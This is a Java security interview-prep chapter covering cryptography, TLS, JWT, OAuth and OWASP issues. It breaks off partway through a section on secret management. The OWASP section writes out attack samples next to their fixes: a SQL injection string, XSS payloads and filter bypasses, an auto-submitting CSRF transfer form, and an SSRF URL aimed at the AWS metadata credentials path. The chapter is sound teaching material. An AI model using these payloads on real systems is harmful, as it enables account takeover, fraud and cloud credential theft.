# Chapter 16: Java Security — Authentication, Encryption & OWASP

> "Security is not a product, but a process. It's not enough to build a wall — you must patrol it, maintain it, and assume someone is already trying to tunnel under it." — Every breach postmortem ever written.

---

## Part 1: Theory Q&A

### Q1. What is the Java Security Architecture? Explain SecurityManager, Policy, and Permissions.

**Answer:**

Java's security architecture is a multi-layered defense system built into the platform:

| Component | Role |
|-----------|------|
| **SecurityManager** | Gatekeeper — checks whether calling code has permission to perform an action |
| **Policy** | Rule book — defines what permissions are granted to which code sources |
| **Permission** | Granular right — e.g., `FilePermission`, `SocketPermission`, `RuntimePermission` |
| **ClassLoader** | Isolation — loads classes from different sources into separate namespaces |
| **Bytecode Verifier** | Integrity — ensures `.class` files haven't been tampered with |

```
Code Source (jar/URL)
        │
        ▼
   ClassLoader (loads & isolates)
        │
        ▼
   Bytecode Verifier (structural check)
        │
        ▼
   SecurityManager.checkPermission()
        │
        ▼
   Policy.getPermissions(CodeSource)
        │
        ▼
   Grant or Deny
```

```java
// Example: Custom SecurityManager (rarely needed post-Java 17)
System.setSecurityManager(new SecurityManager());

// Policy file example (java.policy)
// grant codeBase "file:/app/lib/*" {
//     permission java.io.FilePermission "/tmp/*", "read,write";
//     permission java.net.SocketPermission "api.example.com:443", "connect";
// };
```

> **Important:** `SecurityManager` is deprecated since Java 17 (JEP 411) and will be removed. Modern Java security relies on modules (JPMS), containerization, and OS-level sandboxing. But interview knowledge of the architecture is still expected.

**Follow-up trap:** *"If SecurityManager is deprecated, how do you sandbox untrusted code in modern Java?"*
→ You don't run untrusted code in the same JVM. Use containers, separate processes, or GraalVM isolates.

---

### Q2. Symmetric Encryption (AES) vs Asymmetric Encryption (RSA) — When to use each?

**Answer:**

| Aspect | Symmetric (AES) | Asymmetric (RSA) |
|--------|-----------------|-------------------|
| Keys | Same key encrypts & decrypts | Public key encrypts, private key decrypts |
| Speed | **Fast** — 100x+ faster | **Slow** — computationally expensive |
| Key size | 128/192/256 bits | 2048/4096 bits |
| Use case | Bulk data encryption | Key exchange, digital signatures |
| Key distribution | **Problem** — must share secret key securely | Public key can be freely shared |

**When to use which:**
- **AES**: Encrypting database fields, file encryption, TLS data transfer (after handshake)
- **RSA**: TLS handshake (exchanging AES key), digital signatures, JWT signing (RS256)
- **Real-world pattern**: RSA encrypts the AES key → AES encrypts the data (hybrid encryption)

```java
// AES Encryption
import javax.crypto.Cipher;
import javax.crypto.KeyGenerator;
import javax.crypto.SecretKey;
import javax.crypto.spec.GCMParameterSpec;
import java.security.SecureRandom;

public class AESExample {
    private static final int GCM_TAG_LENGTH = 128;
    private static final int GCM_IV_LENGTH = 12;

    public static byte[] encrypt(byte[] plaintext, SecretKey key) throws Exception {
        byte[] iv = new byte[GCM_IV_LENGTH];
        new SecureRandom().nextBytes(iv);

        Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
        cipher.init(Cipher.ENCRYPT_MODE, key, new GCMParameterSpec(GCM_TAG_LENGTH, iv));
        byte[] ciphertext = cipher.doFinal(plaintext);

        // Prepend IV to ciphertext
        byte[] result = new byte[iv.length + ciphertext.length];
        System.arraycopy(iv, 0, result, 0, iv.length);
        System.arraycopy(ciphertext, 0, result, iv.length, ciphertext.length);
        return result;
    }

    public static byte[] decrypt(byte[] encrypted, SecretKey key) throws Exception {
        byte[] iv = new byte[GCM_IV_LENGTH];
        System.arraycopy(encrypted, 0, iv, 0, iv.length);

        Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
        cipher.init(Cipher.DECRYPT_MODE, key, new GCMParameterSpec(GCM_TAG_LENGTH, iv));
        return cipher.doFinal(encrypted, GCM_IV_LENGTH, encrypted.length - GCM_IV_LENGTH);
    }
}
```

```java
// RSA Encryption
import java.security.KeyPair;
import java.security.KeyPairGenerator;
import javax.crypto.Cipher;

public class RSAExample {
    public static KeyPair generateKeyPair() throws Exception {
        KeyPairGenerator generator = KeyPairGenerator.getInstance("RSA");
        generator.initialize(2048);
        return generator.generateKeyPair();
    }

    public static byte[] encrypt(byte[] data, java.security.PublicKey publicKey) throws Exception {
        Cipher cipher = Cipher.getInstance("RSA/ECB/OAEPWithSHA-256AndMGF1Padding");
        cipher.init(Cipher.ENCRYPT_MODE, publicKey);
        return cipher.doFinal(data);
    }

    public static byte[] decrypt(byte[] data, java.security.PrivateKey privateKey) throws Exception {
        Cipher cipher = Cipher.getInstance("RSA/ECB/OAEPWithSHA-256AndMGF1Padding");
        cipher.init(Cipher.DECRYPT_MODE, privateKey);
        return cipher.doFinal(data);
    }
}
```

> **Never use `RSA/ECB/PKCS1Padding`** in new code — it's vulnerable to padding oracle attacks. Use OAEP.

**Follow-up trap:** *"Can you encrypt 1MB of data with RSA directly?"*
→ No. RSA can only encrypt data smaller than the key size minus padding. For large data, use hybrid encryption: RSA encrypts an AES key, AES encrypts the data.

---

### Q3. Hashing vs Encryption — What is the fundamental difference?

**Answer:**

| Aspect | Hashing | Encryption |
|--------|---------|------------|
| **Reversible?** | **No** — one-way function | **Yes** — can decrypt back |
| Purpose | Integrity verification, password storage | Confidentiality — protecting data |
| Output | Fixed-size digest (256 bits for SHA-256) | Variable-size ciphertext |
| Key required? | No (but salts/secrets can be added) | Yes — encryption key needed |
| Collision resistance | Critical requirement | Not applicable |

**When to use which:**
- **Hashing**: Password storage, file integrity checks, checksums, digital signatures (hash then sign)
- **Encryption**: Storing sensitive data you need to retrieve (credit cards, PII), communication

```java
import java.security.MessageDigest;
import java.util.HexFormat;

// Hashing — ONE WAY, cannot reverse
String password = "myPassword123";
MessageDigest digest = MessageDigest.getInstance("SHA-256");
byte[] hash = digest.digest(password.getBytes("UTF-8"));
String hexHash = HexFormat.of().formatHex(hash);
// "ef92b778bafe771e89245b89ecbc08a44a4e166c06659911881f383d4473e94f"
// You CANNOT get "myPassword123" back from this hash
```

> **Critical:** Never use plain hashing (even SHA-256) for passwords. Use BCrypt/Argon2 (see Q4). SHA-256 can be brute-forced with GPUs at billions of hashes/second.

**Follow-up trap:** *"If hashing is one-way, how do rainbow table attacks work?"*
→ Attackers precompute hashes for common passwords. The hash of "password123" is always the same. That's why you need **salting** — a random value prepended to each password before hashing, making precomputed tables useless.

---

### Q4. Why use BCrypt for passwords? Why not MD5/SHA? How does BCrypt work internally?

**Answer:**

**Why not MD5/SHA:**

| Algorithm | Speed (hashes/sec on GPU) | Problem |
|-----------|--------------------------|---------|
| MD5 | ~40 billion | Trivially brute-forced |
| SHA-256 | ~4 billion | Still too fast |
| BCrypt (cost=12) | ~13,000 | **Intentionally slow** |

BCrypt is a **password hashing function** designed to be slow. Speed is the enemy of password security.

**How BCrypt works internally:**
1. Generate a random 16-byte **salt**
2. Derive an encryption key from `password + salt` using the **Eksblowfish** algorithm
3. Encrypt the string `"OrpheanBeholderScryDoubt"` **64 times** using Eksblowfish (this is the "cost")
4. Combine: `$2b$` + cost + `$` + salt (22 chars) + hash (31 chars)

```
$2b$12$LJ3m4ys3O7dFeLk8pGEKbu.CYaEXBPqVa.JKMYlHLnTLOmI3rlPZi
 │  │  │                      │
 │  │  │                      └── 31-char hash
 │  │  └── 22-char salt (Base64)
 │  └── cost factor (2^12 = 4096 iterations)
 └── version ($2b$ = current recommended)
```

```java
import org.springframework.security.crypto.bcrypt.BCryptPasswordEncoder;

BCryptPasswordEncoder encoder = new BCryptPasswordEncoder(12); // cost factor = 12

// Hash a password
String hashed = encoder.encode("userPassword123");
// "$2b$12$LJ3m4ys3O7dFeLk8pGEKbu.CYaEXBPqVa.JKMYlHLnTLOmI3rlPZi"

// Verify — extracts salt from the hash, re-hashes input, compares
boolean matches = encoder.matches("userPassword123", hashed); // true
boolean wrong = encoder.matches("wrongPassword", hashed);     // false
```

**Choosing the cost factor:**
- Target ~250ms per hash on your hardware
- Cost 10 → ~100ms, Cost 12 → ~300ms, Cost 14 → ~1s
- Too low = brute-forceable. Too high = login takes seconds.

**Follow-up trap:** *"If BCrypt is slow, won't it cause performance issues at scale?"*
→ You only hash on login/registration — maybe a few times per second. If hashing is your bottleneck, you have a design problem (like hashing in a loop). The 250ms overhead per login is negligible.

---

### Q5. Explain Java Cryptography Architecture (JCA) — Providers, KeyGenerator, Cipher

**Answer:**

JCA is Java's framework for cryptographic operations. It follows a **provider-based architecture**:

```
Application Code
      │
      ▼
  JCA API (Cipher, KeyGenerator, MessageDigest, Signature)
      │
      ▼
  SPI (Service Provider Interface)
      │
      ├── SunJCE Provider (default — AES, DES, RSA)
      ├── SunRsaSign Provider (RSA signatures)
      ├── BouncyCastle Provider (extended algorithms)
      └── Custom HSM Provider (hardware security modules)
```

**Core classes:**

| Class | Purpose |
|-------|---------|
| `Cipher` | Encryption/decryption |
| `KeyGenerator` | Generates symmetric keys |
| `KeyPairGenerator` | Generates asymmetric key pairs |
| `MessageDigest` | Hashing (SHA-256, SHA-512) |
| `Signature` | Digital signatures |
| `SecureRandom` | Cryptographically secure random numbers |
| `KeyStore` | Stores keys and certificates |

```java
import javax.crypto.*;
import javax.crypto.spec.*;
import java.security.*;

// 1. Generate AES key
KeyGenerator keyGen = KeyGenerator.getInstance("AES");
keyGen.init(256); // AES-256
SecretKey secretKey = keyGen.generateKey();

// 2. Encrypt with Cipher
Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
byte[] iv = new byte[12];
SecureRandom.getInstanceStrong().nextBytes(iv);
cipher.init(Cipher.ENCRYPT_MODE, secretKey, new GCMParameterSpec(128, iv));

byte[] plaintext = "Sensitive data".getBytes();
byte[] ciphertext = cipher.doFinal(plaintext);

// 3. Decrypt
cipher.init(Cipher.DECRYPT_MODE, secretKey, new GCMParameterSpec(128, iv));
byte[] decrypted = cipher.doFinal(ciphertext);

// 4. List all providers
for (Provider provider : Security.getProviders()) {
    System.out.println(provider.getName() + " v" + provider.getVersionStr());
}
```

> **Always use `AES/GCM/NoPadding`** (Galois/Counter Mode). Never `AES/ECB/PKCS5Padding` — ECB mode leaks patterns in data (the famous "ECB penguin" problem).

**Follow-up trap:** *"What happens if you call `Cipher.getInstance("AES")`?"*
→ The provider chooses the default mode and padding, which is typically `AES/ECB/PKCS5Padding` — insecure. **Always specify mode and padding explicitly.**

---

### Q6. How do Digital Signatures work? Show Java implementation.

**Answer:**

Digital signatures provide **authentication**, **integrity**, and **non-repudiation**:

```
Signing:
  Document → Hash(Document) → Encrypt(Hash, PrivateKey) → Signature

Verification:
  Document → Hash(Document) → computed_hash
  Signature → Decrypt(Signature, PublicKey) → original_hash
  Compare: computed_hash == original_hash ?
```

| Property | Guarantee |
|----------|-----------|
| **Authentication** | Only the private key holder could have signed |
| **Integrity** | Any change to the document invalidates the signature |
| **Non-repudiation** | Signer cannot deny signing (only they have the private key) |

```java
import java.security.*;

public class DigitalSignatureExample {

    public static void main(String[] args) throws Exception {
        // Generate RSA key pair
        KeyPairGenerator keyGen = KeyPairGenerator.getInstance("RSA");
        keyGen.initialize(2048);
        KeyPair keyPair = keyGen.generateKeyPair();

        byte[] document = "Transfer $1000 to Account-XYZ".getBytes();

        // SIGN with private key
        Signature signer = Signature.getInstance("SHA256withRSA");
        signer.initSign(keyPair.getPrivate());
        signer.update(document);
        byte[] signature = signer.sign();

        // VERIFY with public key
        Signature verifier = Signature.getInstance("SHA256withRSA");
        verifier.initVerify(keyPair.getPublic());
        verifier.update(document);
        boolean isValid = verifier.verify(signature);

        System.out.println("Signature valid: " + isValid); // true

        // Tamper with document
        byte[] tampered = "Transfer $9999 to Account-XYZ".getBytes();
        verifier.initVerify(keyPair.getPublic());
        verifier.update(tampered);
        boolean isTamperedValid = verifier.verify(signature);

        System.out.println("Tampered valid: " + isTamperedValid); // false
    }
}
```

**Follow-up trap:** *"Why not just encrypt the entire document with the private key instead of hashing first?"*
→ RSA can only encrypt data smaller than the key size. A 2048-bit key can encrypt at most ~245 bytes. By hashing first (SHA-256 = 32 bytes), you can sign documents of any size.

---

### Q7. Explain the SSL/TLS Handshake — Full Flow

**Answer:**

TLS 1.3 reduced the handshake from 2 round trips to **1 round trip**:

```
TLS 1.3 Handshake (simplified):

Client                                    Server
  │                                          │
  │──── ClientHello ────────────────────────▶│
  │     (supported ciphers, random,          │
  │      key share for key exchange)         │
  │                                          │
  │◀──── ServerHello ────────────────────────│
  │      (chosen cipher, random,             │
  │       key share, certificate,            │
  │       signature, Finished)               │
  │                                          │
  │──── Finished ───────────────────────────▶│
  │     (encrypted with derived keys)        │
  │                                          │
  │◀═══════ Encrypted Data ═════════════════▶│
```

**Step-by-step TLS 1.2 (still common in interviews):**

1. **ClientHello**: Client sends supported cipher suites, TLS version, client random
2. **ServerHello**: Server picks cipher suite, sends server random
3. **Certificate**: Server sends its X.509 certificate (contains public key)
4. **Client verifies certificate**: Checks CA chain, expiry, hostname match
5. **Key Exchange**: Client generates pre-master secret, encrypts with server's public key, sends it
6. **Both derive session keys**: Using client random + server random + pre-master secret
7. **ChangeCipherSpec**: Both switch to symmetric encryption (e.g., AES-256-GCM)
8. **Finished**: Encrypted handshake verification messages
9. **Application Data**: All subsequent data encrypted with AES session key

**Key insight:** RSA/ECDHE is only used for the handshake (key exchange). The actual data transfer uses AES (fast symmetric encryption). This is hybrid encryption in practice.

**Follow-up trap:** *"What is Perfect Forward Secrecy (PFS)?"*
→ With PFS (using ephemeral Diffie-Hellman — ECDHE), even if the server's private key is later compromised, past sessions cannot be decrypted. Each session generates unique ephemeral keys that are discarded after the session. TLS 1.3 **mandates** PFS.

---

### Q8. KeyStore vs TrustStore — What does each hold?

**Answer:**

| Aspect | KeyStore | TrustStore |
|--------|----------|------------|
| **Contains** | Your private keys + certificates | Trusted CA certificates |
| **Purpose** | Prove **your** identity | Verify **others'** identity |
| **Used by** | Server (to present certificate) | Client (to validate server certificate) |
| **JVM default** | None — you create it | `$JAVA_HOME/lib/security/cacerts` |
| **System property** | `javax.net.ssl.keyStore` | `javax.net.ssl.trustStore` |
| **Default password** | N/A | `changeit` (yes, really) |

```
Client                                   Server
  │                                        │
  │   TrustStore                KeyStore   │
  │   ┌──────────┐          ┌──────────┐   │
  │   │ CA Certs │          │ Private  │   │
  │   │ (trust   │◀─verify──│ Key +    │   │
  │   │  these)  │          │ Cert     │   │
  │   └──────────┘          └──────────┘   │
```

```java
// Loading a KeyStore programmatically
KeyStore keyStore = KeyStore.getInstance("PKCS12");
try (FileInputStream fis = new FileInputStream("/path/to/keystore.p12")) {
    keyStore.load(fis, "keystorePassword".toCharArray());
}

// Loading TrustStore
KeyStore trustStore = KeyStore.getInstance("JKS");
try (FileInputStream fis = new FileInputStream("/path/to/truststore.jks")) {
    trustStore.load(fis, "truststorePassword".toCharArray());
}
```

**mTLS (mutual TLS):** Both client AND server present certificates. The client also needs a KeyStore, and the server also needs a TrustStore containing the client's CA. Common in microservice communication.

**Follow-up trap:** *"What's the difference between JKS and PKCS12 format?"*
→ JKS (Java KeyStore) is Java-proprietary. PKCS12 is an industry standard. Since Java 9, the default keystore type is PKCS12. Always prefer PKCS12 for portability.

---

### Q9. How do you configure HTTPS in Java? What is Certificate Pinning?

**Answer:**

```java
// Configuring SSLContext for HTTPS client
import javax.net.ssl.*;
import java.security.KeyStore;

public class HttpsClientConfig {
    public static SSLContext createSSLContext() throws Exception {
        // Load TrustStore
        KeyStore trustStore = KeyStore.getInstance("PKCS12");
        trustStore.load(
            new FileInputStream("/path/to/truststore.p12"),
            "password".toCharArray()
        );

        // Initialize TrustManagerFactory
        TrustManagerFactory tmf = TrustManagerFactory.getInstance(
            TrustManagerFactory.getDefaultAlgorithm()
        );
        tmf.init(trustStore);

        // Build SSLContext
        SSLContext sslContext = SSLContext.getInstance("TLSv1.3");
        sslContext.init(null, tmf.getTrustManagers(), new SecureRandom());
        return sslContext;
    }
}
```

**Certificate Pinning** — hardcoding the expected server certificate (or its public key hash) in the client:

```java
// Spring RestTemplate with certificate pinning
@Bean
public RestTemplate pinnedRestTemplate() throws Exception {
    SSLContext sslContext = SSLContextBuilder.create()
        .loadTrustMaterial(new TrustStrategy() {
            @Override
            public boolean isTrusted(X509Certificate[] chain, String authType) {
                // Verify the certificate's public key hash
                String expectedHash = "sha256/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=";
                String actualHash = computeSha256Pin(chain[0]);
                return expectedHash.equals(actualHash);
            }
        })
        .build();

    HttpClient httpClient = HttpClients.custom()
        .setSSLContext(sslContext)
        .build();

    return new RestTemplateBuilder()
        .requestFactory(() -> new HttpComponentsClientHttpRequestFactory(httpClient))
        .build();
}
```

> **Warning:** Certificate pinning is a double-edged sword. If you pin and the certificate rotates, your client breaks. Use pinning only for high-security scenarios (banking apps) and pin the **CA intermediate certificate** rather than the leaf certificate.

---

### Q10. JWT Structure — Header, Payload, Signature. HS256 vs RS256.

**Answer:**

```
eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.
eyJzdWIiOiJ1c2VyMTIzIiwicm9sZSI6IkFETUlOIiwiZXhwIjoxNzA5MjQ1NjAwfQ.
Sg1v_s1Bb8HtjKIxL3E4Ry...

       HEADER                    PAYLOAD                   SIGNATURE
   (Base64URL)              (Base64URL)              (cryptographic)
```

| Part | Content | Example |
|------|---------|---------|
| **Header** | Algorithm + token type | `{"alg":"RS256","typ":"JWT"}` |
| **Payload** | Claims (sub, exp, iat, custom) | `{"sub":"user123","role":"ADMIN","exp":1709245600}` |
| **Signature** | `HMAC/RSA(base64(header) + "." + base64(payload), secret)` | Tamper-proof seal |

**HS256 vs RS256:**

| Aspect | HS256 (HMAC + SHA256) | RS256 (RSA + SHA256) |
|--------|-----------------------|-----------------------|
| Type | Symmetric — same secret signs & verifies | Asymmetric — private key signs, public key verifies |
| Key | Shared secret (both parties know it) | Key pair (only issuer has private key) |
| Use case | Monolith — one service issues & validates | Microservices — auth service signs, others verify with public key |
| Risk | Secret leak → anyone can forge tokens | Private key leak → forge. Public key leak → no risk |

```java
// HS256 — Symmetric (using jjwt library)
String token = Jwts.builder()
    .setSubject("user123")
    .claim("role", "ADMIN")
    .setIssuedAt(new Date())
    .setExpiration(new Date(System.currentTimeMillis() + 3600_000))
    .signWith(SignatureAlgorithm.HS256, secretKey)
    .compact();

// RS256 — Asymmetric
String token = Jwts.builder()
    .setSubject("user123")
    .claim("role", "ADMIN")
    .setIssuedAt(new Date())
    .setExpiration(new Date(System.currentTimeMillis() + 3600_000))
    .signWith(privateKey, SignatureAlgorithm.RS256)
    .compact();
```

**Follow-up trap:** *"Is JWT encrypted?"*
→ **No.** Standard JWT (JWS) is only **signed**, not encrypted. The payload is Base64URL-encoded — anyone can decode and read it. Never put secrets in JWT claims. If you need encryption, use JWE (JSON Web Encryption), but that's rare.

---

### Q11. JWT Validation — What exactly should you verify?

**Answer:**

Every JWT validation must check **all** of the following:

```java
public Claims validateToken(String token) {
    try {
        return Jwts.parserBuilder()
            .setSigningKey(publicKey)            // 1. Verify signature
            .requireIssuer("auth.myapp.com")     // 2. Check issuer
            .requireAudience("api.myapp.com")    // 3. Check audience
            .setAllowedClockSkewSeconds(60)      // 4. Clock skew tolerance
            .build()
            .parseClaimsJws(token)               // 5. Check expiry (automatic)
            .getBody();
    } catch (ExpiredJwtException e) {
        throw new AuthException("Token expired");
    } catch (JwtException e) {
        throw new AuthException("Invalid token");
    }
}
```

| Check | Why | Attack prevented |
|-------|-----|-----------------|
| **Signature** | Ensures token wasn't tampered | Token forgery |
| **Expiry (`exp`)** | Token has limited lifetime | Stolen token reuse |
| **Issuer (`iss`)** | Token came from your auth server | Token from rogue issuer |
| **Audience (`aud`)** | Token is intended for your service | Token meant for another service |
| **Not Before (`nbf`)** | Token isn't used before allowed time | Premature token use |
| **Algorithm (`alg`)** | Prevent `alg: none` attack | Signature bypass |
| **Clock skew** | Servers may have slightly different clocks | False expiry rejections |

> **Critical vulnerability — the `alg: none` attack:** An attacker modifies the header to `{"alg":"none"}`, removes the signature, and some libraries accept it as valid. Always validate the algorithm is what you expect.

---

### Q12. JWT Refresh Token Pattern — Access Token vs Refresh Token Lifecycle

**Answer:**

```
Login Flow:
  Client → POST /auth/login (credentials) → Auth Server
  Auth Server → { accessToken (15min), refreshToken (7 days) }

API Call:
  Client → GET /api/data + Authorization: Bearer <accessToken>
  Server → validates accessToken → returns data

Token Refresh:
  Client → POST /auth/refresh + { refreshToken }
  Auth Server → validates refresh token → { NEW accessToken, NEW refreshToken }
  (Old refresh token is invalidated — rotation)
```

| Aspect | Access Token | Refresh Token |
|--------|-------------|---------------|
| Lifetime | Short (15 min) | Long (7-30 days) |
| Storage | Memory (JS) / HttpOnly cookie | HttpOnly + Secure cookie / server-side |
| Contains | User claims, permissions | Just a reference/ID |
| Sent with | Every API request | Only to `/auth/refresh` endpoint |
| Revocable? | Not easily (stateless) | Yes (stored in DB, can be deleted) |

```java
@PostMapping("/auth/refresh")
public TokenResponse refresh(@RequestBody RefreshRequest request) {
    RefreshToken stored = refreshTokenRepository
        .findByToken(request.getRefreshToken())
        .orElseThrow(() -> new AuthException("Invalid refresh token"));

    if (stored.getExpiryDate().isBefore(Instant.now())) {
        refreshTokenRepository.delete(stored);
        throw new AuthException("Refresh token expired. Please login again.");
    }

    // Rotate: invalidate old, issue new
    refreshTokenRepository.delete(stored);
    String newAccessToken = jwtService.generateAccessToken(stored.getUser());
    RefreshToken newRefreshToken = refreshTokenService.createRefreshToken(stored.getUser());

    return new TokenResponse(newAccessToken, newRefreshToken.getToken());
}
```

**Follow-up trap:** *"What if someone steals both the access token AND the refresh token?"*
→ Refresh token **rotation** detects this. When a stolen refresh token is reused after the legitimate user already rotated it, the server detects the reuse of an old token and invalidates all tokens for that user (forcing re-login).

---

### Q13. OAuth 2.0 — Authorization Code Flow, Client Credentials, and Why Implicit is Deprecated

**Answer:**

**Authorization Code Flow (most common — user-facing apps):**

```
User → App → Redirect to Auth Server (/authorize)
  → User logs in + consents
  → Auth Server redirects back with ?code=xyz
  → App backend → POST /token (code + client_secret) → Auth Server
  → Auth Server → { access_token, refresh_token }
```

**Client Credentials Flow (machine-to-machine, no user involved):**

```
Service A → POST /token (client_id + client_secret, grant_type=client_credentials)
  → Auth Server → { access_token }
  → Service A → calls Service B with access_token
```

**Why Implicit Flow is deprecated:**
- Access token returned in URL fragment (`#access_token=...`)
- Visible in browser history, referrer headers, logs
- No refresh tokens — must re-authorize when token expires
- PKCE (Proof Key for Code Exchange) solves the same problem securely

| Flow | Use Case | Returns Token In |
|------|----------|-----------------|
| Authorization Code | Web apps with backend | Backend POST (secure) |
| Auth Code + PKCE | SPAs, mobile apps | Backend POST (with code verifier) |
| Client Credentials | Service-to-service | Direct to requester |
| ~~Implicit~~ | ~~SPAs (legacy)~~ | ~~URL fragment (insecure)~~ |

**Follow-up trap:** *"What's the difference between OAuth 2.0 and OpenID Connect?"*
→ OAuth 2.0 is for **authorization** (can this app access your photos?). OpenID Connect (OIDC) is a layer on top for **authentication** (who is this user?). OIDC adds the `id_token` (a JWT containing user identity claims).

---

### Q14. OWASP Top 10 Explained for Backend Developers

**Answer:**

#### SQL Injection

```java
// ❌ VULNERABLE — string concatenation
String query = "SELECT * FROM users WHERE username = '" + username + "'";
// Input: username = "admin' OR '1'='1' --"
// Resulting query: SELECT * FROM users WHERE username = 'admin' OR '1'='1' --'

// ✅ SAFE — PreparedStatement
PreparedStatement ps = conn.prepareStatement(
    "SELECT * FROM users WHERE username = ? AND password = ?"
);
ps.setString(1, username);  // automatically escaped
ps.setString(2, password);
ResultSet rs = ps.executeQuery();
```

#### XSS (Cross-Site Scripting)

| Type | How it works | Example |
|------|-------------|---------|
| **Stored XSS** | Malicious script saved in DB, served to all users | Forum post with `<script>steal(cookies)</script>` |
| **Reflected XSS** | Script in URL, reflected in response | `search?q=<script>alert(1)</script>` |

Prevention: **Output encoding.** Never render user input as raw HTML.

#### CSRF (Cross-Site Request Forgery)

```
Attacker's page:
<form action="https://bank.com/transfer" method="POST">
    <input type="hidden" name="to" value="attacker-account" />
    <input type="hidden" name="amount" value="10000" />
</form>
<script>document.forms[0].submit();</script>
```

Prevention: **CSRF token** (random token in form + session, compared on server) or **SameSite cookies**.

#### IDOR (Insecure Direct Object Reference)

```java
// ❌ VULNERABLE — no ownership check
@GetMapping("/api/orders/{orderId}")
public Order getOrder(@PathVariable Long orderId) {
    return orderRepository.findById(orderId).orElseThrow(); // Any user can see any order
}

// ✅ FIXED — ownership check
@GetMapping("/api/orders/{orderId}")
public Order getOrder(@PathVariable Long orderId, Authentication auth) {
    Order order = orderRepository.findById(orderId).orElseThrow();
    if (!order.getUserId().equals(auth.getUserId())) {
        throw new AccessDeniedException("Not your order");
    }
    return order;
}
```

#### SSRF (Server-Side Request Forgery)

```java
// ❌ VULNERABLE — user controls URL for server-side request
@GetMapping("/fetch")
public String fetchUrl(@RequestParam String url) {
    return restTemplate.getForObject(url, String.class);
    // Attacker: /fetch?url=http://169.254.169.254/latest/meta-data/iam/credentials
    // → Accesses AWS metadata service from inside the network
}
```

---

### Q15. Input Validation — Whitelist vs Blacklist Approach

**Answer:**

| Approach | Strategy | Reliability |
|----------|----------|-------------|
| **Whitelist** (allowlist) | Define what IS allowed | **Preferred** — secure by default |
| **Blacklist** (denylist) | Define what is NOT allowed | **Fragile** — attackers find bypasses |

```java
// ❌ Blacklist — always incomplete
if (input.contains("<script>")) { reject(); }
// Bypass: <SCRIPT>, <img onerror=...>, <svg onload=...>

// ✅ Whitelist — only allow known-good
if (!input.matches("[a-zA-Z0-9_-]+")) { reject(); }
```

**Spring Validation Annotations:**

```java
public class CreateUserRequest {
    @NotBlank(message = "Username is required")
    @Size(min = 3, max = 50)
    @Pattern(regexp = "^[a-zA-Z0-9_]+$", message = "Alphanumeric and underscore only")
    private String username;

    @NotBlank
    @Email(message = "Must be a valid email")
    private String email;

    @NotBlank
    @Size(min = 8, max = 100)
    private String password;

    @Min(0) @Max(150)
    private int age;
}

@PostMapping("/users")
public ResponseEntity<?> createUser(@Valid @RequestBody CreateUserRequest req) {
    // Validation happens automatically via @Valid
}
```

**Follow-up trap:** *"Is client-side validation enough?"*
→ **Absolutely not.** Client-side validation is for UX (fast feedback). Server-side validation is for security. An attacker can bypass any client-side check with curl or Postman.

---

### Q16. CORS — Same-Origin Policy, Preflight Requests, Configuration

**Answer:**

**Same-Origin Policy:** Browsers block requests from `app.com` to `api.other.com` unless the server explicitly allows it via CORS headers.

**Preflight request:** For "non-simple" requests (PUT/DELETE, custom headers, JSON content-type), the browser first sends an `OPTIONS` request:

```
Browser → OPTIONS /api/data
  Origin: https://app.com
  Access-Control-Request-Method: POST
  Access-Control-Request-Headers: Content-Type, Authorization

Server → 200 OK
  Access-Control-Allow-Origin: https://app.com
  Access-Control-Allow-Methods: GET, POST, PUT
  Access-Control-Allow-Headers: Content-Type, Authorization
  Access-Control-Max-Age: 3600

Browser → POST /api/data (actual request)
```

```java
// Spring CORS configuration
@Configuration
public class CorsConfig implements WebMvcConfigurer {
    @Override
    public void addCorsMappings(CorsRegistry registry) {
        registry.addMapping("/api/**")
            .allowedOrigins("https://app.mycompany.com")  // NOT "*" in production
            .allowedMethods("GET", "POST", "PUT", "DELETE")
            .allowedHeaders("Authorization", "Content-Type")
            .allowCredentials(true)  // needed for cookies
            .maxAge(3600);           // cache preflight for 1 hour
    }
}
```

> **Never use `allowedOrigins("*")` with `allowCredentials(true)`** — browsers reject this combination, and it's a security misconfiguration.

---

### Q17. Rate Limiting — Token Bucket, Sliding Window, Implementation

**Answer:**

| Algorithm | How it works | Pros | Cons |
|-----------|-------------|------|------|
| **Token Bucket** | Bucket holds N tokens, refills at rate R. Each request takes 1 token | Allows bursts up to bucket size | Burst can overwhelm backend |
| **Sliding Window** | Count requests in last N seconds using timestamp log | Smooth rate enforcement | More memory (stores timestamps) |
| **Fixed Window** | Count requests per calendar window (e.g., per minute) | Simple | Boundary problem: 2x burst at window edges |
| **Sliding Window Counter** | Weighted average of current + previous window | Best of both | Slightly complex |

```java
// Simple token bucket with Redis (pseudocode)
@Component
public class RateLimiter {
    private final RedisTemplate<String, String> redis;

    public boolean isAllowed(String clientId, int maxRequests, int windowSeconds) {
        String key = "rate:" + clientId;
        Long count = redis.opsForValue().increment(key);
        if (count == 1) {
            redis.expire(key, Duration.ofSeconds(windowSeconds));
        }
        return count <= maxRequests;
    }
}

// Usage in filter
@Component
public class RateLimitFilter extends OncePerRequestFilter {
    @Override
    protected void doFilterInternal(HttpServletRequest req, HttpServletResponse res,
                                     FilterChain chain) throws ServletException, IOException {
        String clientIp = req.getRemoteAddr();
        if (!rateLimiter.isAllowed(clientIp, 100, 60)) {
            res.setStatus(429);
            res.getWriter().write("Too many requests");
            return;
        }
        chain.doFilter(req, res);
    }
}
```

**Follow-up trap:** *"Should you rate limit by IP or by user?"*
→ Both. IP-based catches unauthenticated abuse. User-based prevents authenticated abuse. Also consider: API key–based, endpoint-specific limits (login endpoint should be much stricter).

---

### Q18. Secret Management — "Never in Code"

**Answer:**

**From worst to best:**

| Approach | Security | Problem |
|----------|----------|---------|
| ❌ Hardcoded in source | Terrible | Committed to Git = leaked forever |
| ❌ `application.properties` | Bad | Also in version control |
| ⚠️ Environment variables | Acceptable | Can leak via process listing, logs |
| ✅ Config server (Spring Cloud Config) | Good | Centralized, encrypted, audited |
| ✅✅ Vault (HashiCorp, AWS Secrets Manager, Azure Key Vault) | Best | Dynamic secrets, rotation, audit trail |

```java
// ❌ NEVER THIS
private static final String DB_PASSWORD = "super-secret-123";

// ❌ NOT THIS EITHER (in application.properties)
// spring.datasource.password=super-secret-123

// ✅ Environment variable
// spring.datasource.password=${DB_PASSWORD}

// ✅✅ Vault integration (Spring Cloud Vault)
// spring.cloud.vault.uri=https://vault.mycompany.com
